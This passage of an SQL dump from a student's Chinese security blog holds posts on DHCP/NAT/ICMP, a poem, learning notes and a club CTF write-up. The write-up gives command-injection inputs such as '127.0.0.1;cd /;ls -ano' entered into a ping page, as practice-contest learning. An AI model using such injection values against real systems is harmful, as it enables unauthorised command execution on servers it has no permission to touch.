DHCP 在生活中我们是很常见的了，我们的电脑通常都是通过DHCP 动态获取 IP 地址，大大省去了配 IP 信息繁琐的过程。

接下来，我们来看看我们的电脑是如何通过 4 个步骤的过程，获取到 IP 的。

### DHCP 工作流程

![Q](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuYPIh1qKGjHLr2pYtjymVffCBkfPNBTkqVrUm5jeKzQ66ibTyjwzPOKg%2F640)

DHCP 交互的 4 个步骤：

- 客户端首先发起 DHCP 发现报文（DHCP DISCOVER） 的 IP 数据报，由于客户端没有 IP 地址，也不知道 DHCP 服务器的地址，所以使用的是 UDP 广播通信，其使用的广播目的地址是 255.255.255.255（端口 67） 并且使用 0.0.0.0（端口 68） 作为源 IP 地址。DHCP 客户端将该 IP 数据报传递给链路层，链路层然后将帧广播到所有的网络中设备。

- DHCP 服务器收到 DHCP 发现报文时，用 DHCP 提供报文（DHCP OFFER） 向客户端做出响应。该报文仍然使用 IP 广播地址 255.255.255.255，该报文信息携带服务器提供可租约的 IP 地址、子网掩码、默认网关、DNS 服务器以及 IP 地址租用期。

- 客户端收到一个或多个服务器的 DHCP 提供报文后，从中选择一个服务器，并向选中的服务器发送 DHCP 请求报文（DHCP REQUEST进行响应，回显配置的参数。

- 最后，服务端用 DHCP ACK 报文对 DHCP 请求报文进行响应，应答所要求的参数。

一旦客户端收到 DHCP ACK 后，交互便完成了，并且客户端能够在租用期内使用 DHCP 服务器分配的 IP 地址。

如果租约的 DHCP IP 地址快期后，客户端会向服务器发送 DHCP 请求报文：服务器如果同意继续租用，则用 DHCP ACK 报文进行应答，客户端就会延长租期。

服务器如果不同意继续租用，则用 DHCP NACK 报文，客户端就要停止使用租约的 IP 地址。

可以发现，DHCP 交互中，全程都是使用 UDP 广播通信。

> 咦，用的是广播，那如果 DHCP 服务器和客户端不是在同一个局域网内，路由器又不会转发广播包，那不是每个网络都要配一个 DHCP 服务器？

所以，为了解决这一问题，就出现了 DHCP 中继代理。

![R](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuezueicuibFDLTA4HnZ1gRIcibyd6bb2ZBIeicWPOANEKNYyBX6oclnj7qg%2F640)

有了 DHCP 中继代理以后，对不同网段的 IP 地址分配也可以由一个 DHCP 服务器统一进行管理。

DHCP 客户端会向 DHCP 中继代理发送 DHCP 请求包，而 DHCP 中继代理在收到这个广播包以后，再以单播的形式发给 DHCP 服务器。

服务器端收到该包以后再向 DHCP 中继代理返回应答，并由 DHCP 中继代理将此包转发给 DHCP 客户端 。

因此，DHCP 服务器即使不在同一个链路上也可以实现统一分配管理IP地址。

NAT 网络地址转换 

IPv4 的地址是非常紧缺的，在前面我们也提到可以通过无分类地址来减缓 IPv4 地址耗尽的速度，但是互联网的用户增速是非常惊人的，所以 IPv4 地址依然有被耗尽的危险。

于是，提出了一个种网络地址转换 NAT 的方法，再次缓解了IPv4 地址耗尽的问题。

简单的来说 NAT 就是在同个公司、家庭、教室内的主机对外部通信时，把私有 IP 地址转换成公有 IP 地址。

![S](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yugY7SM2icID4T8YRDmzOSlvxvC9OzC7CociaCibuodYyibJFLrG4dFia5szA%2F640)

> 那不是 N 个 私有 IP 地址，你就要 N 个公有 IP 地址？这怎么就缓解了 IPv4 地址耗尽的问题？这不瞎扯吗？

确实是，普通的 NAT 转换没什么意义。

由于绝大多数的网络应用都是使用传输层协议 TCP 或 UDP 来传输数据的。因此，可以把 IP 地址 + 端口号一起进行转换。

这样，就用一个全球 IP 地址就可以了，这种转换技术就叫网络地址与端口转换 NAPT。

很抽象？来，看下面的图解就能瞬间明白了

- NAPT

![T](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yu7icmfGYzhic3Ee3MgfX32iadOHK46TBlxN54ibcsnUh9yqweJ1nPKU4XFQ%2F640)

图中有两个客户端 192.168.1.10 和 192.168.1.11 同时与服务器 183.232.231.172 进行通信，并且这两个客户端的本地端口都是 1025。

此时，两个私有 IP 地址都转换 IP 地址为公有地址120.229.175.121，但是以不同的端口号作为区分。

于是，生成一个 NAPT 路由器的转换表，就可以正确地转换地址跟端口的组合，令客户端 A、B 能同时与服务器之间进行通信。
这种转换表在 NAT 路由器上自动生成。

例如，在 TCP 的情况下，建立 TCP 连接首次握手时的 SYN 包一经发出，就会生成这个表。而后又随着收到关闭连接时发出 FIN 包的确认应答从表中被删除。

ICMP 互联网控制报文协议 

ICMP 全称是 Internet Control Message Protocol，也就是互联网控制报文协议。

里面有个关键词 —— 控制，如何控制的呢？

网络包在复杂的网络传输环境里，常常会遇到各种问题。

当遇到问题的时候，总不能死个不明不白，没头没脑的作风不是计算机网络的风格。

所以需要传出消息，报告遇到了什么问题，这样才可以调整传输策略，以此来控制整个局面。

ICMP 功能都有啥？

ICMP 主要的功能包括：确认 IP 包是否成功送达目标地址、报告发送过程中 IP 包被废弃的原因和改善网络设置等。

在 IP 通信中如果某个 IP 包因为某种原因未能达到目标地址，那么这个具体的原因将由 ICMP 负责通知。

![U](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yusiax37LzM4ibIbxxRRFTFAqWXgl6bWc4jT4P996QccrEYHO5kmNZdpzQ%2F640)

如上图例子，主机 A 向主机 B 发送了数据包，由于某种原因，途中的路由器 2 未能发现主机 B 的存在，这时，路由器 2 就会向主机 A 发送一个 ICMP 目标不可达数据包，说明发往主机 B 的包未能成功。ICMP 的这种通知消息会使用 IP 进行发送。

因此，从路由器 2 返回的 ICMP 包会按照往常的路由控制先经过路由器 1 再转发给主机 A 。收到该 ICMP 包的主机 A 则分解 ICMP 的首部和数据域以后得知具体发生问题的原因。

ICMP 大致可以分为两大类：
- 一类是用于诊断的查询消息，也就是「查询报文类型」
- 另一类是通知出错原因的错误消息，也就是「差错报文类型」

![V](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yu1ZoVFjDAkMarJfrCvxEpzaoTGXMvnXy9icbOffypVYDjx5L7hAenogg%2F640)



','网络协议基础 要摸清网络，那么第一步肯定是要清楚网络协议的分层结构，看分层结构相当于从上帝视角来看网络，这样后续针对每一个层深入学习就不会摸不着头脑。 对于同一台设备上的进程间通信，有很多种方式，比如有管道、消息队列、共享内存、信号等方式，',ARRAY[]::text[],'published','2026-05-06',44) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (15,'a-bad-day','A bad day.','晨间的喜报还没来得及焐热，\
勋章就折射出午后刺眼的冷光。\
大使的委任状，复赛的入场券，\
在那个瞬间，都成了对他人的伪装。

我明明能一眼拆解 SQL 的伪装，\
看穿那行 SELECT * FROM users 的贪婪，\
可当审视的目光凝成一座山，\
我竟像个门外汉，在基础的门槛前瘫痪。

大脑在刹那间宕机、断电、失守，\
那些本该脱口而出的逻辑,绕成了死结。\
我看着对方质疑的眼神，像看一场处决，\
嘴里的沉默，正一点点把自尊撕裂。

“还是没能摆脱那个失败的自己吗？”\
这句话熟练得让人心疼，带着旧病的余温。\
我厌恶这反复的沉沦，\
厌恶那些因聪明而偷过的懒，和随波逐流的晨。

我惯用 AI 去填补指尖的空白，\
以为看破了题干，就不必再躬身入局。\
可现实的防火墙，终究不只是一行过滤，\
它考验的是：在崩塌边缘，我是否还能找回自己。

这一天，从云端跌进泥潭，\
满身的泥点，是我给傲慢交的罚款。\
我承认我还没痊愈，承认我也会心乱，\
但既然看清了乱麻，就从今晚开始，一根根理断。','晨间的喜报还没来得及焐热，\ 勋章就折射出午后刺眼的冷光。\ 大使的委任状，复赛的入场券，\ 在那个瞬间，都成了对他人的伪装。 我明明能一眼拆解 SQL 的伪装，\ 看穿那行 SELECT FROM users 的贪婪，\ 可当审视的目光凝',ARRAY[]::text[],'published','2026-04-29',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (14,'从零开始的网络安全学习之路-2-初入ctf大门','从零开始的网络安全学习之路 - 2 初入CTF大门','# 从零开始的网络安全学习之路 - 2 初入CTF大门

过去的一周，我一边刷CTF题目，一边开发我的智能防火墙项目。周末这两天甚至没碰代码——硬坐了两天玩MC服务器。

突然想起来还有个博客，于是把这周的经历记下来，分享给你。

除了偶尔刷刷 [unsec.zone](https://unsec.zone) 的题，大部分时间都在写代码。社团这边组织了一场内网环境的CTF比赛，题目范围不大，都是老师自己出的。我就从Web题开始说起吧。

---

## 一、Web题

### 1. robots.txt 泄露

第一道题很简单，考的是通过 `robots.txt` 查看网站结构。访问 `X.X.X.X:XXXX/robots.txt`，发现输出中有一个 `flag.txt`。直接在URL后面加上 `/flag.txt`，就拿到了flag。

> 有时候最基础的配置错误，就是最大的漏洞。

### 2. F12 源码泄露

第二道题是个查询功能，输入一些危险语句都会被过滤。一开始没思路，顺手打开F12看源代码——结果发现一个乱码名称的PHP文件。访问那个文件，再次查看源代码，flag就藏在注释里。

> 提示：永远不要相信前端。也永远不要以为别人不会看你的注释。

### 3. 命令注入

第三道题是一个模拟ping的页面。输入 `127.0.0.1`，会返回Windows下CMD的ping结果。典型的命令注入。

我在 `127.0.0.1` 后面加上 `;ls -ano`，查到了一个 `flag.txt`。访问这个文件，返回的内容是：

```
flag{Th1s_1s_n0t_fl4g!!!}
```

交回平台，果然错误。这不是真的flag，应该是障眼法。

已知服务器是Linux。我尝试访问根目录：

```
127.0.0.1;cd /;ls -ano
```

根目录下又出现了一个 `flag.txt`。这次返回的是一堆**Base32密文**。二话不说，打开小工具解码。如果用Python写，大概是这样：

```python
import base64
m = "这里放flag文件中的密文"
t = base64.b32decode(m)
print(t)
```

解码后得到真正的flag。

> 命令注入的关键：不仅要会执行，还要会探索目录结构。

---

## 二、流量分析题

题目提到收发两端通过ICMP消息通信。打开Wireshark分析，确认大部分流量都是ICMP协议后，直接过滤出来。

将过滤后的内容全选导出，用VS Code的列选择模式批量选中数据内容，提取后就是完整的flag。

**小插曲**：比赛时不知道软件出了什么问题，导出的格式不适合列选择模式，也不适合正则匹配。没办法，只能逐个数据包手动拼接Hex值。好在flag不长，很快手动挖完了——有惊无险。

> 工具掉链子的时候，手工就是最后的底牌。

---

## 三、杂项题（图片隐写）

### 1. 坤坤的jpg

第一张图是“坤坤”的jpg。先看属性，没有隐藏信息。打开 **WinHex** 搜索，按 `Ctrl+F` 输入 `flag`，编码选ASCII，不区分大小写——很快在底层中段位置找到了flag。

> jpg 格式的隐写，很多时候直接搜字符串就能捡到漏。

### 2. 校徽的png

另一道题因为上传错了文件，赛后半小时才重新放出来。这是一道典型的“图里藏图”。

图片是png格式，没法像jpg那样直接搜字符串。我用 **StegSolve** 打开，依次查看颜色通道。翻到**红通道0**的时候，发现图片上方有一片乱码，占据了整个顶部。

于是使用 `Analyse` → `Image Analyser`，选择 **LSB First**、**RGB模式**，勾选三个颜色通道的0号位。预览发现是一个PNG图片，保存后得到了另一张图。

这道题没有flag，最终答案就是那张校徽图片。

> PNG隐写常用LSB（最低有效位）隐藏数据。StegSolve是必会工具。

---

## 写在最后

第一次打社团内网的CTF，题目不难，但过程很有意思。从Web到流量分析再到隐写，每个方向都摸了一下。虽然周末偷懒玩了两天MC，但该学的还是在学。

下一步，继续刷题，继续写代码。技术这东西，急不来。

---

**如果你也在打CTF，欢迎交流。**','从零开始的网络安全学习之路 2 初入CTF大门 过去的一周，我一边刷CTF题目，一边开发我的智能防火墙项目。周末这两天甚至没碰代码——硬坐了两天玩MC服务器。 突然想起来还有个博客，于是把这周的经历记下来，分享给你。 除了偶尔刷刷 unse',ARRAY[]::text[],'published','2026-04-20',5) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (13,'从零开始的网络安全学习之路-1-筑基入门','从零开始的网络安全学习之路 - 1 筑基入门','# 1. 筑基入门

要想建一座大楼，最重要的不是它有多高，而是地基有多牢。**大楼的所有重量都压在地基上，地基必须足够稳固，大楼才能站得稳。**

学习任何一门技术都是如此。如果你是毫无基础，又习惯于考前或比赛前临时抱佛脚，还指望拿个奖——其他科目我不评价，但网络安全这条路，**基本不可能**。

我们能做的就是：
> **君子报仇，十年不晚。**

像《飞驰人生》里的张弛，被算计、不被看好，那就提高自己的竞争力，用大量实战积累经验，让那些人羡慕去吧。

---

## 1.1 学好至少一门编程语言

如果你从没学过编程，个人推荐从 **Python** 或 **C语言** 开始。

- **Python** 是解释型语言，代码通俗、跨平台强，适合快速上手。缺点是执行效率略低。
- **C语言** 是编译型语言，执行速度快、内存消耗少，还能通过指针操作内存（接近硬件）。缺点是语法晦涩、跨平台性弱，写不好容易出严重bug。

> PS：Python的核心解释器就是用C写的；大部分操作系统的内核也是C语言。

**怎么学？**

- 去B站找系统性教程，比如黑马程序员的课程（上百小时）。速成课也可以，但打基础建议选前者。
- 遇到不懂的，善用AI：DeepSeek（开启深度思考）、豆包、通义千问。
- 想要学习氛围？清华的 **OpenMAIC** 可以把任何文档变成多智能体沉浸式课堂。

> 我们真的处在一个极为方便的时代。但方便的前提是：**学完要记笔记，记完要复习**。

**用什么写代码？**

| 语言               | 推荐IDE                           | 说明                          |
| ------------------ | --------------------------------- | ----------------------------- |
| C/C++/C#           | Visual Studio（年份版）           | 原生集成，功能强大            |
| 通用（轻量）       | VS Code                           | 插件生态强，适合写JS/Python等 |
| Python（大型项目） | PyCharm                           | JetBrains出品，专业           |
| PHP/Java/Go        | PhpStorm / IntelliJ IDEA / Goland | 同样是JetBrains家族           |

如果你以后专攻Web方向，还可以学 PHP、JavaScript、Java。JS建议用VS Code，其他用对应IDE。

---

## 1.2 善于发现问题、提出问题、解决问题

学计算机，每天都会遇到各种奇奇怪怪的报错。如果卡住不动，很容易让人怀疑自己。

**第一步：自己动手**

1. 看日志——报错信息里往往有答案。英语不好就复制到百度翻译、谷歌翻译。
2. 搜索报错信息——在GitHub、CSDN、Stack Overflow找已知解决方案。
3. 问AI——把完整报错贴给DeepSeek（不要只截图）。

**第二步：向人提问（最后的手段）**

如果你把上面三步都做了还没解决，再去请教别人。但**提问是一门学问**。

很多人一上来就丢一张截图，或者问“代码报错怎么办”——这既解决不了任何问题，也会让他人血压飙升，**轻则骂你几句，重则不可描述。**

请务必阅读 **《提问的智慧》**（GitHub上有中文版）。提问时至少做到：

- 描述你做了什么操作、出现了什么错误（粘贴完整报错）
- 说明你的环境：操作系统版本、工具版本
- 说出你已经尝试过的解决方案和结果

> 当然，如果你财力雄厚，可以花钱请人一对一解答——那以上建议可以无视。

---

## 1.3 科学存放你的学习资料、项目和工具

给磁盘分区这件事，90%的人都会，但真正做到的没几个。

我身边有些打过很多比赛的学长，重装系统后还要狼狈地重新配环境。为了避免这种麻烦：

- **不要把软件全塞C盘**。安装时手动改路径（如 D:\Tools\...）
- **分类存放**。不需要像我分四大类，但至少要分清楚：`Projects/`、`Tools/`、`Documents/`、`Downloads/`
- **备份**：有钱可以买一块1TB移动固态硬盘（目前约900元，可以等降价）

> 截至2026年4月，PCIe 4.0 1TB SSD均价还在899元左右。不急着用可以再等等。

---

## 1.4 关于网络环境和必备工具

有些高校的校园网可以直接访问 Google、GitHub 等学术网站。如果不行，你可能需要自行了解一些概念：

> 关键词：酸酸乳、v2、小猫、机场、梯子、IEPL专线……

**本笔记不提供具体工具或教程**，请找身边有经验的朋友帮忙，并注意遵守法律法规。

**推荐几个实用工具和网站：**

| 工具/网站     | 用途                                          |
| ------------- | --------------------------------------------- |
| Everything    | 秒级搜索文件                                  |
| Git           | 版本管理                                      |
| Typora        | Markdown写作                                  |
| PowerShell 7+ | 比系统自带的老版本好用（Microsoft Store可装） |
| Docker        | 轻量级虚拟化                                  |
| GitHub        | 开源项目社区                                  |
| 安娜的档案    | 免费电子图书馆                                |

**操作系统：** 大部分网安人用Windows，但一定要会Linux。推荐 **Kali Linux**——专为渗透测试设计的发行版，集成600+工具，开箱即用。可以用VMware Workstation装虚拟机来跑。

> 以上工具的具体安装配置，之后会单独出教程。

---

## 小结

作为初学者，你要养成四个习惯：

1. **坚持写代码**（哪怕每天半小时）
2. **学会独立解决问题**（看日志→搜索→问AI→问人）
3. **整理好环境**（分门别类、定期备份）
4. **保持兴趣**（这条路大部分时间枯燥，大佬也是从小白过来的）

如果你发现实在学不下去，转专业也不丢人——**切勿折磨自己，断送前程**。

**技术这东西，急不来。千万不要轻易放弃自己。**

相信未来的你，也能掌握这门“魔法”。

---
## 写在最后

这篇文章写到这里，本来应该结束了。但我还想多说几句，不是关于技术，而是关于我自己的一些想法。

我曾经参加过某地区职业院校技能大赛。说实话，我经常觉得自己还没到那个程度，能妄图凭一己之力去推动什么行业发展。但当我看到主办方学校把比赛的答案提前藏在桌洞里，鬼鬼祟祟地掏出来背的时候——**我不能接受**。

我始终保持着自己认知里面那种所谓的“正义”——听起来有点幼稚，但我不打算改。

**这类的主办学校只会让选手会个基本的语句，然后像填鸭式教学那样死记硬背，无脑灌输。结果就是你拼死拼活拼出了一个二等奖，而人家只需要动动嘴，往培训机构手里塞点金币，就能瞬间让你的努力付诸东流。**

我不是在宣扬一些极端的思想，这是我的真实经历。毕竟人家是真金白银掏出来举办这个比赛的，不给人家个好处人家肯定不上。

我始终相信太阳底下没有新鲜事。那些不公平、那些潜规则、那些让人心寒的操作，早就存在，以后也很难消失。只不过，革命必会有牺牲。甚至有可能，包括我们在内，要很多代人去牺牲，去一点一点弥补政策下的阴影。

有人可能会说，你这是愤青。

我想说，愤青是只骂不干。我骂了，我也在干。我在学技术，在写笔记，在认真想自己该往哪走。

每一个行业的变化，最开始都不是靠那些“行业大佬”推动的。大佬们忙着在现有规则里获利，哪有动力去改规则？真正推动变化的，往往是那些“还没到那个程度”的人——因为他们看到了问题，而且还没学会对问题视而不见。

我看到了比赛作弊的事实，我也写出来了。
我的朋友在培训机构企业待过，告诉我“快跑”，我始终不能忘却这句话。

可当别人告诉我“这行就这样，认了吧”的时候，我认不了。

因为这是我的底线原则，这样的选择不会让我上新闻，不会让我成为英雄，但它把我慢慢变成了另外一种人：
> —— 我知道这行很烂，但还是很愿意认真做事

我不知道未来会怎样。也许我改变不了什么，但几年后有没有可能会被另一个和我一样的后来者看到呢？

我现在要做的，就是把技术学扎实，把眼睛睁大，把该说的话说出来，把该做的事做好，然后活下去，活成自己想要的样子。

或许等我以后有能力了，不管是技术能力还是话语权，那时候再回头看今天写的这些东西……

**我会感谢自己没把那股劲儿丢了**

我深知这条路走得不轻松，但我真的在走。毕竟——
> 技术这东西，急不来。正义也是。','1. 筑基入门 要想建一座大楼，最重要的不是它有多高，而是地基有多牢。 大楼的所有重量都压在地基上，地基必须足够稳固，大楼才能站得稳。 学习任何一门技术都是如此。如果你是毫无基础，又习惯于考前或比赛前临时抱佛脚，还指望拿个奖——其他科目我不',ARRAY[]::text[],'published','2026-04-02',11) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (12,'dzid-vip-临时邮局成立','DZID.VIP 临时邮局成立！','https://temp-email-api.dz1d.vip/

这是我用CloudFlare Temp Email项目搭建的一个临时邮箱服务，用户可以用于注册一些需要邮箱接码的平台~~（随意丢大芬）~~

站点访问密码：`dz1d`或者`dazidian`

如果有更好的建议，欢迎在留言板留言，或者联系dazidian@vip.qq.com','https://temp email api.dz1d.vip/ 这是我用CloudFlare Temp Email项目搭建的一个临时邮箱服务，用户可以用于注册一些需要邮箱接码的平台 （随意丢大芬） 站点访问密码： dz1d 或者 dazi',ARRAY[]::text[],'published','2026-04-01',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (11,'From0ToExpert_Security_Start','从零开始的网络安全学习之路 - 0 前情提要','## 0 前情提要


这是我**第一次**尝试用 **Markdown** 记录整条网络安全学习之路。

> 有句老话说得好：好记性不如 Markdown。

接下来，我将从一个完全小白的视角，详细讲述我是如何学习网络安全，并把它作为一份饭碗的。

首先，先从为什么选择这条路说起。

 ### 0.1 为什么走上这条路？

我从小就对计算机有浓厚的兴趣。

幼儿园小班的时候，我已经能熟练操作DVD机了。记得有一次，老师让我去取光盘放动画片。我按下弹出键，把光盘放正，轻轻推入——吱的一声，碟片自己钻进了机器里。那一刻我像刘姥姥进大观园一样，觉得这太神奇了。从那以后，我对这些电子设备愈发好奇。

那时候表哥家里摆着电脑，桌面上散落着各种电子元件。他用的还是Office 2010，我在旁边看得多了，也耳濡目染学了不少。

小学时，我在计算机课上表现不错。金山打字通练着练着，手速就到了四五十字每分钟。加上Scratch的基础，我对编程有了初步印象。那时候最火的一个词就是“黑客”，我天真地以为打字快、编程好就是黑客，以为自己未来一定能成为其中一员。

偶然的机会，我看到表哥书架上摆着Java教程。上网一搜，迎面而来的是大量晦涩的计算机知识，看得我头晕目眩。但有一句话深深吸引了我：

>  “风靡全球的沙盒游戏《我的世界》就是使用Java语言开发的”

我当时震惊了——原来Java这么厉害。

2016年，我正式开始了Java学习之路。那段时间我做了一个手术，好几个周没法上学，正好利用这段时间在家研究编程。我看的第一个教程是**动力节点**的直播课。

后来到了9月，因为小学翻新重修，我转入了离家很近的一所九年一贯制学校。

四年级入学后，学校开设了**Python**和**C语言**课程。我英语成绩一直不错，编程语言的单词和语法基本都能看懂。尤其是Python，读起来就像人说的话一样自然。两年的锻炼下来，到了六年级毕业时，我已经积累了不少基础。

初一是我过得最开心的一年。

疫情让我们在家待了五个月，这段时间我的Java基础已经可以开发小游戏，甚至能写**Bukkit插件**了。我在花雨庭服务器创建了自己的团队，也就是现在的**DarkStation**。

那时候我们一边在服务器里钓鱼挂机，一边挂着网课学Python。

千万千万别学我——这样做的代价，后面会一并还回来。

“混”过初中这几年，中考时我付出了代价。270分的文化课成绩，只能考入当地最好的中专。

第一年末，我面临分流的选择：

是留在这里学网络技术，还是转入普通高中继续深耕文化课？

我选了前者。

我有技术基础，也很佩服团队里那些大佬——他们写的项目像施展魔法一样高效。我想，反正自己也成不了凤凰，不如干脆深耕技术。

> 但请记住：千万不要轻易放弃自己。

幸运的是，我遇到了良师——江湖人称“飞哥”。

飞哥这几年一直对我关照有加，带我学技术、报培训、打比赛。我受他照顾太多，真的是百年难遇的好老师。可惜比赛结果并不理想，止步于省三等奖。其实从第一次参赛我就明白，无论国赛、省赛还是市赛，都难免有些身不由己。

那段时间因为我的倔强，一年半几乎没进过教室，付出了惨痛代价，也惹了不少麻烦。

后来我通过单招进入现在的大专。

报单招时，我有三个方向可选：网络技术、信息安全、计算机应用。我没有选择更精进的网络技术，而是选了自己从未涉足的方向——**信息安全**。然后，我如愿考中了。

说实话，那时我对网络安全的了解，还停留在《黑客帝国》《我是谁：没有绝对安全的系统》里那些科幻场景——像魔法一样，几分钟就能黑入一个系统。

------

 ## 1 真正踏入安全的大门

入学的第一个月，我就被现实狠狠敲了一棒。

我原以为信息安全是那种酷炫的、敲几下键盘就能掌控全局的技术，结果第一堂课，老师在讲——**二进制**。

“同学们，今天我们来学习十进制转二进制。”

我当时坐在教室里，盯着黑板上的“1101 0110”，脑子里只有一个念头：这和黑客有什么关系？

后来我才慢慢明白，计算机不认识“黑客”，只认识0和1。你想让它听你的话，就得先学会它听得懂的语言。

那段时间很枯燥，甚至有点劝退。网络基础、操作系统、密码学原理……每一门课都像是硬邦邦的砖头，堆在我面前，等着我一块一块搬开。

但我忍住了。因为我记得飞哥说过一句话：

> “技术这东西，急不来。你越是想跳过去，后面就越得绕回来补课。”

------

 ## 2 第一次接触“真东西”

大一中期，我认识了一位学长。

说是认识，其实就是我单方面想让他记住我。没什么拿得出手的东西，我就用Vue写了个网站模板，算是见面礼。很长一段时间内，我和学长聊的也很频繁。后来他给我指了个方向：“想学安全，先打好基础，把DVWA打一遍。”

我点开SQL注入那一栏，照着教程，在输入框里打了一个单引号。

页面崩了。

不是那种炫酷的弹窗，就是一个白底黑字的报错页面，写着“You have an error in your SQL syntax”。

但我盯着那个报错页面，心跳突然加速了。

不是因为报错有多厉害，而是因为我意识到——**我真的能让程序“犯错”**。

那天晚上，我回到宿舍，打开电脑，装了Kali Linux，搭了DVWA，把SQL注入、XSS、文件上传每个模块都打了一遍。打到凌晨两点，室友都在打呼噜了，我还对着屏幕上那个弹出的计算器窗口傻笑。

那是我的第一个“shell”——虽然只是个弹窗，但我兴奋得一夜没睡好。

------

 ## 3 现在的我：还在路上

坦白说，我现在还处于“从入门到放弃的边缘反复横跳”的阶段。

老师课上讲的东西，我能听懂七八成，但真让我自己动手，经常卡住。Burp Suite的拦截功能怎么不生效？Nmap扫出来的端口哪些值得关注？SQL注入的payload怎么老是报错？

这些问题，我得一个一个去搜、去试、去踩坑。

有时候一下午就卡在一个问题上，翻了几十个帖子，最后发现只是少打了个空格。

那种感觉挺挫败的。

但我也在慢慢积累一些“自己的东西”：

 - 用Markdown开始记录每天学到的新知识点，虽然很零碎，但回头看能知道自己学了什么
 - 在虚拟机上搭了DVWA和Pikachu靶场，SQL注入练到第15关了
 - 开始习惯用F12看网页请求，有时候刷学校网站也会下意识瞄一眼Network面板
 - 注册了补天和漏洞盒子的账号，还没提交过漏洞，但会看别人的公开报告，学习他们是怎么挖的

------

 ## 4 那些让我焦虑的事

说实话，我也经常焦虑。

看着网上那些同龄人，有的已经能挖到高危漏洞了，有的在CTF里拿奖了，有的甚至开始接项目赚钱了。

而我呢？还在跟SQL注入的第10关死磕。

有时候刷到那些“大一新生挖到第一个漏洞”的帖子，心里会咯噔一下——我怎么还没挖到？

但我后来想明白了一件事：

**网上的帖子不会告诉你，他可能初中就开始学编程了；也不会告诉你，他挖到那个漏洞之前，可能试了一百次都失败了。**

每个人的节奏不一样。我起步晚一点，那就多花点时间。别人走得快，不代表我走的路是错的。

------

 ## 5 接下来的计划

现在是大一下半年，我想给自己定个目标：

**暑假之前，至少在靶场上独立打通一套完整的漏洞流程（信息收集→漏洞发现→利用→报告）**

具体来说：

  1. **把SQL注入练透**：至少把SQLi-Labs打到第30关，不仅要会用手工注入，还要理解背后的原理
  2. **学完Burp Suite基础功能**：Proxy、Repeater、Intruder这三个要能熟练用起来
  3. **尝试提交第一个漏洞**：不管是教育SRC还是公益SRC，哪怕是个低危，也要完整走一遍流程
  4. **坚持写笔记**：每周至少一篇，记录这周学了什么、卡在了哪里、怎么解决的

我也不知道这个目标能不能实现，但至少，先定下来，然后一点点往前走。

------

 ## 6 写在最后

这篇文章，写给自己，也写给和我一样刚上路的人。

如果你也在学安全，也在和SQL注入较劲，也在看那些看不懂的文章，也在怀疑自己是不是太慢了——

别急。

**技术这东西，急不来。**

我还在路上，还没吃到饭，但至少，碗已经在手上了。

未完待续。等我挖到第一个漏洞，再来更新。','0 前情提要 这是我 第一次 尝试用 Markdown 记录整条网络安全学习之路。 有句老话说得好：好记性不如 Markdown。 接下来，我将从一个完全小白的视角，详细讲述我是如何学习网络安全，并把它作为一份饭碗的。 首先，先从为什么选择',ARRAY[]::text[],'published','2026-03-31',9) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (10,'19-y-o','19 y.o.','Happy birthday to me～![1000009195.jpg](blob:https://dz1d.vip/c621c5fa-4643-4d18-83a7-48f91b15aca0)

','Happy birthday to me～',ARRAY['birthday']::text[],'published','2026-03-25',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (9,'about-dsmcc','关于 DSMCC','# Who We Are?

## DarkStation Minecraft Server 
> 携手探索，共建方块世界 | Hand in hand to explore, co-build the block world.

# What We Do?
## DarkStation是一支年轻的开发团队，始创于`2020年`，致力于为我的世界玩家打造一个流畅、稳定、人性化的高质量商业服务器。
## 同时，我们扶持乡村、贫困地区的发展，每年我们会将部分的服务器收益捐助给需要的社会群体，助力贫困地区经济实力发展。

# Where We Are?
